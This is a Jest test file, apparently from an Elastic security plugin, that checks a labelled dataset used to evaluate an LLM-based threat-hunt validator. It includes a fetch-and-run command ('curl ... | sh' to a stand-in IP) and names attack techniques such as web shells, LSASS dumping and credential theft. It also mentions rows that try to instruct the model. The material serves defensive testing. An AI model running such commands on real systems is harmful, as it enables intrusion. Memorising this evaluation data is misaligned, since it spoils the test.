/*
 * Copyright Elasticsearch B.V. and/or licensed to Elasticsearch B.V. under one
 * or more contributor license agreements. Licensed under the Elastic License
 * 2.0; you may not use this file except in compliance with the Elastic License
 * 2.0.
 */

import {
  HUNT_MATCH_MAX_ROWS,
  validateHuntMatch,
} from '@kbn/alertzero-plugin/server/services/watches/hunt/validation/validate_hunt_match';
import {
  matchValidationDataset,
  NO_BASELINE_BENIGN_CEILING,
} from '../../datasets/match_validation';
import type { MatchLabel, MatchTag, MatchValidationExample } from './types';

const withTag = (tag: MatchTag) =>
  matchValidationDataset.filter(({ metadata }) => metadata.tags.includes(tag));
const withLabel = (label: MatchLabel) =>
  matchValidationDataset.filter(({ output }) => output.label === label);
const ids = (examples: MatchValidationExample[]) => examples.map(({ id }) => id).sort();
const original = matchValidationDataset.filter(
  ({ metadata }) => !metadata.tags.includes('no_baseline') && !metadata.tags.includes('cut_input')
);
const promptSentFor = async ({ input }: MatchValidationExample): Promise<string> => {
  const invoke = jest.fn().mockResolvedValue({
    verdict: 'inconclusive',
    severity: 'medium',
    reason: 'reason',
    row_ids: [],
  });
  const model = {
    connector: { connectorId: 'prompt-only', metadata: {} },
    chatModel: { withStructuredOutput: () => ({ invoke }) },
    inferenceClient: {},
  } as unknown as Parameters<typeof validateHuntMatch>[0]['model'];
  await validateHuntMatch({ model, input });
  return invoke.mock.calls[0][0];
};
const commandLineInEveryRow = ({ input }: MatchValidationExample) =>
  input.rows.every(({ fields }) => typeof fields['process.command_line'] === 'string');

describe('match validation dataset', () => {
  it('has 41 cases with unique ids: 21 malicious, 20 benign, 17 at the row limit', () => {
    const caseIds = matchValidationDataset.map(({ id }) => id);

    expect(caseIds).toHaveLength(41);
    expect(new Set(caseIds).size).toBe(caseIds.length);
    expect(withLabel('malicious')).toHaveLength(21);
    expect(withLabel('benign')).toHaveLength(20);
    expect(matchValidationDataset.filter(({ input }) => input.row_limit_reached)).toHaveLength(17);
  });

  it('keeps the 32 measured cases: 18 malicious and 14 benign', () => {
    expect(original).toHaveLength(32);
    expect(original.filter(({ output }) => output.label === 'benign')).toHaveLength(14);
  });

  it('has 12 measured malicious cases under the row limit with a command line in every row', () => {
    const selected = original.filter(
      (example) =>
        example.output.label === 'malicious' &&
        !example.input.row_limit_reached &&
        commandLineInEveryRow(example)
    );

    expect(ids(selected)).toEqual(
      [
        'cron-malicious-web-shell',
        'systemd-malicious-web-shell',
        'ssh-keys-malicious-key-appended',
        'ssh-keys-malicious-botnet-key',
        'cron-malicious-row-pleads-approved-change',
        'ssh-keys-malicious-row-fakes-system-message',
        'scheduled-task-malicious-rundll32',
        'shadow-copies-malicious-delete-all',
        'lsass-malicious-comsvcs-dump',
        'aws-credentials-malicious-postinstall-theft',
        'download-malicious-web-server-worker',
        'discovery-malicious-web-server-worker',
      ].sort()
    );
  });

  it('has three benign customer-modeled cases, all at the row limit', () => {
    const customerModeled = withTag('customer_modeled');

    expect(customerModeled).toHaveLength(3);
    for (const { output, input } of customerModeled) {
      expect(output.label).toBe('benign');
      expect(input.row_limit_reached).toBe(true);
    }
  });

  it('has two malicious rows that try to instruct the model, and a row past the limit', () => {
    expect(withTag('injection')).toHaveLength(2);
    expect(withTag('injection').every(({ output }) => output.label === 'malicious')).toBe(true);
    expect(withTag('beyond_row_limit').length).toBeGreaterThanOrEqual(1);
  });

  it('adds six benign cases under the row limit, three cut from the customer-modeled cases', () => {
    const added = withTag('no_baseline');
    const customerQueries = new Set(withTag('customer_modeled').map(({ input }) => input.esql));

    expect(added).toHaveLength(6);
    for (const { output, input } of added) {
      expect(output.label).toBe('benign');
      expect(input.row_limit_reached).toBe(false);
      expect(input.rows.length).toBeLessThan(HUNT_MATCH_MAX_ROWS);
    }
    expect(added.filter(({ input }) => customerQueries.has(input.esql))).toHaveLength(3);
  });

  it.each<[string, Array<string | RegExp>, string[]]>([
    ['cron-malicious-cut-command-line', [/ \[cut: \d+ more characters\]"/], ['203.0.113.47']],
    [
      'archive-malicious-cut-file-list',
      ['"[cut: 4 more items]"'],
      ['/home/gitlab-runner/.aws/credentials', '/home/gitlab-runner/.npmrc'],
    ],
    [
      'cron-malicious-long-report',
      [
        'Drop a web shell.',
        / \[cut: \d+ more characters\]\n<\/report_story>/,
        'curl -fsSL http://203.0.113.47/a.sh | sh',
      ],
      [],
    ],
  ])(
    '%s is cut in the prompt the check sends, as the case intends',
    async (caseId, shown, notShown) => {
      const example = matchValidationDataset.find(({ id }) => id === caseId);
      const prompt = example ? await promptSentFor(example) : '';

      expect(example?.metadata.tags).toContain('cut_input');
      expect(example?.output).toMatchObject({ label: 'malicious' });
      for (const text of shown) {
        expect(prompt).toMatch(text);
      }
      for (const text of notShown) {
        expect(prompt).not.toContain(text);
      }
    }
  );

  it('counts a cut value or list as settled by inconclusive, and a cut report as not', () => {
    expect(withTag('cut_input').map(({ id, output }) => [id, output.also_correct ?? []])).toEqual([
      ['cron-malicious-cut-command-line', ['inconclusive']],
      ['archive-malicious-cut-file-list', ['inconclusive']],
      ['cron-malicious-long-report', []],
    ]);
  });

  it('fixes the ceiling for the cases with no baseline', () => {
    expect(NO_BASELINE_BENIGN_CEILING).toEqual({
      maxSuspectedRuns: 5,
      ofRuns: 30,
      maxSeverity: 'medium',
    });
  });

  it('pairs each core technique as benign and as malicious', () => {
    const labelsByPair = new Map<string, Set<string>>();
    for (const { metadata, output } of original) {
      const labels = labelsByPair.get(metadata.pair) ?? new Set<string>();
      labels.add(output.label);
      labelsByPair.set(metadata.pair, labels);
    }

    for (const pair of [
      'cron',
      'systemd',
      'ssh_keys',
      'ssh_keys_botnet',
      'scheduled_task',
      'shadow_copies',
      'lsass',
      'aws_credentials',
      'download',
      'discovery',
      'cron_no_process',
    ]) {
      expect([...(labelsByPair.get(pair) ?? [])].sort()).toEqual(['benign', 'malicious']);
    }
  });

  it.each(matchValidationDataset.map((example) => [example.id, example] as const))(
    '%s has well-formed rows and expectations',
    (_id, { input, output }) => {
      const rowIds = input.rows.map(({ id }) => id);

      expect(Object.keys(input).sort()).toEqual(
        ['attack_story', 'esql', 'row_limit_reached', 'rows', 'technique'].sort()
      );
      expect(input.rows.length).toBeGreaterThan(0);
      expect(input.rows.length).toBeLessThanOrEqual(HUNT_MATCH_MAX_ROWS);
      expect(new Set(rowIds).size).toBe(rowIds.length);
      expect(input.row_limit_reached).toBe(input.rows.length === HUNT_MATCH_MAX_ROWS);
      for (const keyRowId of output.key_row_ids) {
        expect(rowIds).toContain(keyRowId);
      }
      if (output.label === 'benign') {
        expect(output.key_row_ids).toEqual([]);
      }
      expect(output.expected_outcomes).toEqual(
        input.row_limit_reached || output.label === 'benign'
          ? ['needs_review']
          : ['suspected', 'needs_review']
      );
    }
  );
});
